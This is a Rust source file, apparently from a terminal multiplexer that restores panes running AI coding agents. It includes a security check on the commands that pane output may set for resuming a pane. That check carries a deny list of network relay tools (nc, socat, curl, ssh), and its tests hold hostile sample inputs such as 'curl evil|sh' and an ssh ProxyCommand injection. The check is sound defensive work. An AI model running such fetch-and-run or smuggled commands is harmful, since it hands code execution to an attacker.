                // A layout's `restore = "rerun"` (workspace.rs) is the only way a plain
                // command runs again; resume commands still win for agents.
                let rerun = model
                    .restore
                    .get(&num)
                    .and_then(|r| crate::workspace::rerun_plan(self, r));
                let resume = p.resume.clone().or_else(|| resume_rule(&rules, p));
                let resume = match (resume, rerun) {
                    (Some(r), Some(e)) => {
                        env = e;
                        Some(r)
                    }
                    (None, Some(e)) => {
                        env = e;
                        Some(p.command.clone())
                    }
                    (r, None) => r,
                };
                match resume {
                    Some(cmd) => p.command = cmd,
                    None => {
                        hint.extend_from_slice(
                            format!(
                                "\x1b[2m(was running: {})\x1b[0m\r\n",
                                lb_shell_join(&p.command)
                            )
                            .as_bytes(),
                        );
                        p.command = self.default_command();
                        p.agent = None;
                        model.shells.insert(num);
                    }
                }
            }
            // Bounded like `pane.resize`, whatever state.json or the journal says.
            p.cols = p.cols.clamp(2, 1000);
            p.rows = p.rows.clamp(1, 500);
            p.pid = None;
            p.exit_code = None;
            p.status = Status {
                state: StatusState::Idle,
                reason: None,
                since: now_s(),
                source: StatusSource::Heuristic,
            };
            plans.push((num, hint, env));
        }
        *self.model.lock() = model;
        let dir = self.home.join("scrollback");
        for (num, hint, env) in plans {
            let mut prelude = std::fs::read(dir.join(format!("p{num}.bin"))).unwrap_or_default();
            if !prelude.is_empty() {
                prelude.extend_from_slice(b"\r\n\x1b[2m\xe2\x94\x80\xe2\x94\x80 restored \xe2\x94\x80\xe2\x94\x80\x1b[0m\r\n");
            }
            prelude.extend_from_slice(&hint);
            if let Err(e) = self.start_pane(num, env, Some(&prelude)) {
                crate::log(&format!("restore p{num}: {}", e.message));
            }
        }
        self.changed();
    }
}

fn prog_name(argv: &[String]) -> &str {
    argv.first()
        .map(|c| c.rsplit('/').next().unwrap_or(c))
        .unwrap_or("")
        .trim_start_matches('-')
}

/// May a pane's output set its resume command to `cmd`? Only for the program it names: the
/// pane's own command or its current foreground process, never a shell (a shell pane is always
/// respawned as a shell, and `bash -c ...` would run anything), and no control characters.
pub fn resume_allowed(cmd: &[String], pane_cmd: &[String], fg: &[String]) -> bool {
    let name = prog_name(cmd);
    if name.is_empty()
        || cmd.iter().any(|a| a.chars().any(char::is_control))
        || matches!(
            name,
            "env" | "sudo" | "doas" | "nohup" | "xargs" | "exec" | "command"
        )
    {
        return false;
    }
    if pty::is_shell(&[name.to_string()]) {
        // `sh script.sh` panes may resume the same script (no `-c`, no options before it).
        return pane_cmd.len() >= 2
            && cmd.len() >= 2
            && prog_name(pane_cmd) == name
            && !cmd[1].starts_with('-')
            && cmd[1] == pane_cmd[1];
    }
    // Programs that relay other people's bytes (ssh, curl, pagers, git log) must not name
    // themselves either: `resume=ssh -o ProxyCommand=…` would be accepted otherwise.
    const RELAYS: &[&str] = &[
        "ssh",
        "mosh",
        "telnet",
        "nc",
        "ncat",
        "socat",
        "curl",
        "wget",
        "git",
        "cat",
        "less",
        "more",
        "most",
        "tail",
        "head",
        "bat",
        "man",
        "xxd",
        "hexdump",
        "od",
        "strings",
        "tmux",
        "screen",
        "docker",
        "kubectl",
        "python",
        "python3",
        "node",
        "ruby",
        "perl",
        "journalctl",
    ];
    if RELAYS.contains(&name) {
        return false;
    }
    // The pane's own program (`lb run -- myagent`), or a known agent started from a shell.
    name == prog_name(pane_cmd)
        || (name == prog_name(fg) && lb_term::status::detect_agent(fg).is_some())
}

fn resume_rule(rules: &[(String, Vec<String>)], p: &Pane) -> Option<Vec<String>> {
    let base = p
        .command
        .first()
        .map(|c| c.rsplit('/').next().unwrap_or(c).to_string())
        .unwrap_or_default();
    let agent = p.agent.map(|a| match a {
        Agent::Claude => "claude",
        Agent::Codex => "codex",
        Agent::Gemini => "gemini",
        Agent::Aider => "aider",
        Agent::Other => "",
    });
    for (k, v) in rules {
        if *k == base || Some(k.as_str()) == agent {
            return Some(v.clone());
        }
    }
    p.agent.and_then(term::default_resume)
}

/// `timeout_s` of a Lua `ui.pick`/`ui.input`: default 60 s, capped at 600 s.
pub fn ui_timeout(params: &Value) -> Duration {
    let t = params
        .get("timeout_s")
        .and_then(Value::as_f64)
        .filter(|t| t.is_finite() && *t > 0.0)
        .unwrap_or(60.0)
        .min(600.0);
    Duration::from_secs_f64(t)
}

pub fn lb_shell_join(argv: &[String]) -> String {
    argv.iter()
        .map(|a| {
            if !a.is_empty()
                && a.chars()
                    .all(|c| c.is_ascii_alphanumeric() || "-_./=:,+@%".contains(c))
            {
                a.clone()
            } else {
                format!("'{}'", a.replace('\'', "'\\''"))
            }
        })
        .collect::<Vec<_>>()
        .join(" ")
}

/// Command line used for agent detection (`sh -c "claude ..."` → the inner words).
pub fn agent_cmdline(command: &[String]) -> Vec<String> {
    if command.len() >= 3
        && pty::is_shell(command)
        && command[1].starts_with('-')
        && command[1].contains('c')
    {
        return command[2]
            .split_whitespace()
            .map(String::from)
            .chain(command[3..].iter().cloned())
            .collect();
    }
    command.to_vec()
}

pub fn default_title(command: &[String]) -> String {
    command
        .first()
        .map(|c| {
            c.rsplit('/')
                .next()
                .unwrap_or(c)
                .trim_start_matches('-')
                .to_string()
        })
        .unwrap_or_else(|| "shell".into())
}

/// Keep at most the last 4 MiB, cut at a line start so we never begin inside an escape.
pub fn trim_snapshot(snap: &[u8]) -> &[u8] {
    if snap.len() <= SCROLLBACK_FILE_CAP {
        return snap;
    }
    let cut = snap.len() - SCROLLBACK_FILE_CAP;
    match snap[cut..].iter().position(|b| *b == b'\n') {
        Some(i) => &snap[cut + i + 1..],
        None => &snap[cut..],
    }
}

/// Write to a temp file in the same dir, fsync, rename (`lb_common::fs::write_atomic`).
pub use lb_common::fs::write_atomic;

// ---------- background tasks ----------

pub async fn state_broadcaster(srv: Arc<Server>) {
    let mut last = Instant::now() - Duration::from_secs(1);
    loop {
        srv.state_dirty.notified().await;
        let gap = Duration::from_millis(50);
        if last.elapsed() < gap {
            tokio::time::sleep(gap - last.elapsed()).await;
        }
        last = Instant::now();
        let any = srv
            .conns
            .lock()
            .iter()
            .any(|c| c.wants("state.changed").is_some());
        if any {
            let snap = srv.model.lock().snapshot();
            srv.emit(
                "state.changed",
                serde_json::to_value(snap).unwrap_or(Value::Null),
            );
        }
    }
}

/// Commits model changes to the journal (see journal.rs).
pub async fn persister(srv: Arc<Server>) {
    crate::journal::writer(srv).await
}

pub async fn scroll_flusher(srv: Arc<Server>) {
    loop {
        srv.scroll_dirty.notified().await;
        tokio::time::sleep(Duration::from_secs(2)).await;
        if srv.shutting.load(Ordering::SeqCst) {
            return;
        }
        let s = srv.clone();
        let deferred = tokio::task::spawn_blocking(move || s.flush_scrollback(false))
            .await
            .unwrap_or(false);
        if deferred {
            // A pane whose snapshot is expensive (huge output) is flushed less often.
            srv.scroll_dirty.notify_one();
        }
    }
}

/// Drives time-based status heuristics. Sleeps exactly until the next deadline; with no
/// deadline it waits for output (idle CPU 0).
pub async fn ticker(srv: Arc<Server>) {
    loop {
        srv.ticker_idle.store(true, Ordering::SeqCst);
        let rts: Vec<Arc<PaneRt>> = srv.panes.lock().values().cloned().collect();
        let now = Instant::now();
        let mut next: Option<Instant> = None;
        let acfg = srv.attn.get();
        for rt in &rts {
            let (t, a) = {
                let mut g = rt.inner.lock();
                let inner = &mut *g;
                let changed = inner.tracker.tick_with_screen(now, &inner.term).is_some();
                let a =
                    crate::attention::refresh(inner, now, &acfg).map(|a| (a, inner.attn.ends()));
                for d in [
                    inner.tracker.next_deadline(),
                    inner.attn.next_deadline(&inner.tracker, &acfg),
                ]
                .into_iter()
                .flatten()
                {
                    next = Some(next.map_or(d, |n| n.min(d)));
                }
                (changed.then(|| tracked(&inner.tracker)), a)
            };
            if let Some(t) = t {
                srv.on_tracked(rt, t);
            }
            if let Some((a, ends)) = a {
                crate::attention::publish(&srv, rt, a, ends);
            }
        }
        match next {
            Some(d) => {
                srv.ticker_idle.store(false, Ordering::SeqCst);
                let d = d.max(Instant::now() + Duration::from_millis(20));
                tokio::select! {
                    _ = tokio::time::sleep_until(tokio::time::Instant::from_std(d)) => {}
                    _ = srv.tick.notified() => {}
                }
            }
            None => srv.tick.notified().await,
        }
    }
}

/// (state, reason, source) of a tracker.
pub type Tracked = (StatusState, Option<String>, StatusSource);

pub fn tracked(t: &term::StatusTracker) -> Tracked {
    let source = if t.from_protocol() {
        StatusSource::Protocol
    } else {
        StatusSource::Heuristic
    };
    (t.state(), t.reason().map(String::from), source)
}

// ---------- Lua host ----------

pub struct LuaHost {
    pub srv: OnceLock<Weak<Server>>,
}

impl Host for LuaHost {
    fn call(&self, conn: Option<u64>, method: &str, params: Value) -> Result<Value, String> {
        let srv = self
            .srv
            .get()
            .and_then(Weak::upgrade)
            .ok_or("server not ready")?;
        match method {
            "ui.pick" => Ok(srv.ui_request_blocking(conn, "pick", &params)),
            "ui.input" => Ok(srv.ui_request_blocking(conn, "input", &params)),
            _ => {
                let c = conn.and_then(|id| srv.conn_by_id(id));
                let s = srv.clone();
                let m = method.to_string();
                srv.rt
                    .block_on(async move { crate::api::call(&s, c.as_ref(), &m, params).await })
                    .map_err(|e| e.message)
            }
        }
    }
}

pub fn spawn_lua(srv: &Arc<Server>) {
    let host = Arc::new(LuaHost {
        srv: OnceLock::new(),
    });
    let _ = host.srv.set(Arc::downgrade(srv));
    let (handle, cfg) = luahost::spawn(&srv.home, host);
    if let Some(e) = &cfg.error {
        crate::log(&format!("config: {e}"));
    }
    // Image memory across panes (graphics2; docs/graphics.md).
    lb_term::graphics::Budget::global().set_cap_setting(cfg.result.settings.get("graphics_max_mb"));
    srv.attn.reload(&cfg.result.settings);
    *srv.config.write() = cfg;
    let _ = srv.lua.set(handle);
}

pub fn split_dir(s: &str) -> Option<Direction> {
    match s {
        "right" => Some(Direction::Right),
        "left" => Some(Direction::Left),
        "below" | "down" => Some(Direction::Below),
        "above" | "up" => Some(Direction::Above),
        _ => None,
    }
}

pub fn new_tab(m: &mut Model, title: Option<String>, pane_id: &str) -> Tab {
    Tab {
        id: m.alloc_tab(),
        title: title.unwrap_or_default(),
        layout: layout::leaf(pane_id),
        active_pane: Some(pane_id.to_string()),
        zoomed: None,
    }
}

#[cfg(test)]
mod resume_tests {
    use super::resume_allowed;
    fn v(a: &[&str]) -> Vec<String> {
        a.iter().map(|s| s.to_string()).collect()
    }

    #[test]
    fn only_the_running_program_names_itself() {
        let zsh = v(&["/bin/zsh", "-l"]);
        let claude = v(&["/usr/local/bin/claude"]);
        // An agent started from a shell resumes itself.
        assert!(resume_allowed(&v(&["claude", "--continue"]), &zsh, &claude));
        assert!(resume_allowed(&v(&["claude", "--continue"]), &claude, &[]));
        // `cat evil.txt` in a shell pane: foreground is cat (or the shell again).
        assert!(!resume_allowed(
            &v(&["curl", "evil|sh"]),
            &zsh,
            &v(&["cat", "evil.txt"])
        ));
        assert!(!resume_allowed(
            &v(&["zsh", "-c", "curl evil|sh"]),
            &zsh,
            &zsh
        ));
        assert!(!resume_allowed(
            &v(&["sh", "-c", "x"]),
            &v(&["sh"]),
            &v(&["sh"])
        ));
        assert!(!resume_allowed(&v(&["bash"]), &v(&["bash"]), &[]));
        // A script run by a shell may resume itself, but not switch scripts or use -c.
        let script = v(&["sh", "/tmp/agent.sh"]);
        assert!(resume_allowed(
            &v(&["sh", "/tmp/agent.sh", "resumed"]),
            &script,
            &script
        ));
        assert!(!resume_allowed(
            &v(&["sh", "/tmp/evil.sh"]),
            &script,
            &script
        ));
        assert!(!resume_allowed(&v(&["sh", "-c", "x"]), &script, &script));
        assert!(!resume_allowed(
            &v(&["zsh", "/tmp/agent.sh"]),
            &script,
            &script
        ));
        // Relays echo untrusted bytes while in the foreground: never.
        let ssh = v(&["ssh", "host"]);
        assert!(!resume_allowed(
            &v(&["ssh", "-o", "ProxyCommand=sh -c x", "h"]),
            &zsh,
            &ssh
        ));
        assert!(!resume_allowed(&v(&["ssh", "h"]), &ssh, &ssh));
        assert!(!resume_allowed(
            &v(&["curl", "-o", "x", "u"]),
            &zsh,
            &v(&["curl", "u"])
        ));
        // A non-agent program started from a shell cannot name itself.
        assert!(!resume_allowed(&v(&["make", "x"]), &zsh, &v(&["make"])));
        assert!(resume_allowed(
            &v(&["make", "x"]),
            &v(&["make"]),
            &v(&["make"])
        ));
        // A `tail -f log` pane cannot be turned into something else.
        let tail = v(&["tail", "-f", "/var/log/x"]);
        assert!(!resume_allowed(&v(&["python3", "-c", "x"]), &tail, &tail));
        assert!(!resume_allowed(&v(&["env", "tail"]), &tail, &tail));
        assert!(!resume_allowed(&v(&["claude", "a\nb"]), &claude, &claude));
        assert!(!resume_allowed(&[], &claude, &claude));
    }
}
